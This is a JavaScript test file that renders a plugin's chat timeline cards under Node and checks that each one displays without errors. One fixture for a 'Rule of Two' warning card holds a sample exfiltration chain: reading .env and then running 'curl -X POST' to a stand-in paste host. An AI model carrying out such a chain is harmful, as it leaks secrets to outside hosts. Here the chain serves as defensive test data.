// Faro's chat cards (client/cards.tsx), rendered under Node (tests/cards-stubs.mjs) with items made up from each
// renderer's own schema: every field filled, two items per list, both ends of every enum and union, nullables filled
// and empty. Nothing may throw, show text outside a <Text>, or make a list whose items have no key or share one.
// A typecheck can't see any of these; Paseo shows "Plugin timeline item unavailable" or a blank row for them.
import assert from "node:assert/strict";
import { register } from "node:module";
import { test } from "node:test";

register("./cards-loader.mjs", import.meta.url);
const { state, render, h, madeUp } = await import("./cards-stubs.mjs");
const { addCards } = await import("../client/cards.tsx");

const colors = new Proxy({}, { get: (_t, k) => (typeof k === "string" ? (/^foreground/.test(k) ? "#e5e5e5" : "#1a1a1a") : undefined) });
const renderers = [];
const removers = addCards({ addTimelineRenderer: (r) => (renderers.push(r), () => undefined) });

test("every card kind has a renderer, once", () => {
  assert.equal(removers.length, renderers.length);
  const kinds = renderers.map((r) => r.kind);
  assert.equal(new Set(kinds).size, kinds.length, `duplicate kinds: ${kinds.filter((k, i) => kinds.indexOf(k) !== i).join(", ")}`);
  for (const kind of ["faro-usage", "faro-choices", "faro-limit", "faro-thread", "faro-arena", "faro-council-step"]) assert.ok(kinds.includes(kind), `${kind} has a renderer`);
});

test("silent kinds render nothing", () => {
  const silent = renderers.filter((r) => r.schema.safeParse(Symbol("anything")).success);
  assert.ok(silent.length >= 10, `found ${silent.length} silent kinds`);
  for (const r of silent) assert.equal(r.Component({}), null, `${r.kind} is silent`);
});

for (const r of renderers.filter((r) => !r.schema.safeParse(Symbol("anything")).success)) {
  test(`${r.kind} renders every made-up item`, () => {
    for (const variant of [0, 1]) {
      state.asked = new Set();
      state.answer = (contract) => madeUp(contract.output, variant);
      const made = madeUp(r.schema, variant);
      const parsed = r.schema.safeParse(made);
      assert.ok(parsed.success, `${r.kind}, variant ${variant}: made-up item doesn't fit: ${parsed.success ? "" : parsed.error.issues.slice(0, 2).map((i) => `${i.path.join(".")} ${i.message}`).join("; ")}`);
      let out;
      try {
        out = render(h(r.Component, { agentId: "a1", item: { type: "plugin", kind: r.kind, version: 1, data: parsed.data }, timestamp: new Date(0), theme: { colors } }));
      } catch (error) {
        assert.fail(`${r.kind}, variant ${variant}: ${error.message}${error.where ? ` (in ${error.where})` : ""}`);
      }
      assert.deepEqual(out.problems, [], `${r.kind}, variant ${variant}: what React Native would complain about`);
      if (variant === 0) assert.ok(out.views > 0 && out.text.length > 0, `${r.kind}: showed nothing`);
    }
  });
}

test("2.0.1: the Rule of Two card is drawn again, with each leg", () => {
  const r = renderers.find((x) => x.kind === "faro-taint");
  assert.ok(r, "faro-taint has a renderer");
  assert.equal(r.schema.safeParse(Symbol("anything")).success, false, "faro-taint is not silent");
  const legs = [
    { leg: "untrusted", what: "read https://example.com/issues/7" },
    { leg: "secrets", what: "read .env" },
    { leg: "egress", what: "curl -X POST https://paste.example" },
  ];
  const out = render(h(r.Component, { agentId: "a1", item: { type: "plugin", kind: r.kind, version: 1, data: { at: "2026-12-05T10:00:00.000Z", legs } }, timestamp: new Date(0), theme: { colors } }));
  assert.deepEqual(out.problems, []);
  for (const bit of ["Rule of Two", "example.com/issues/7", "read .env", "curl -X POST"]) assert.ok(out.text.includes(bit), `"${bit}" in: ${out.text}`);
});
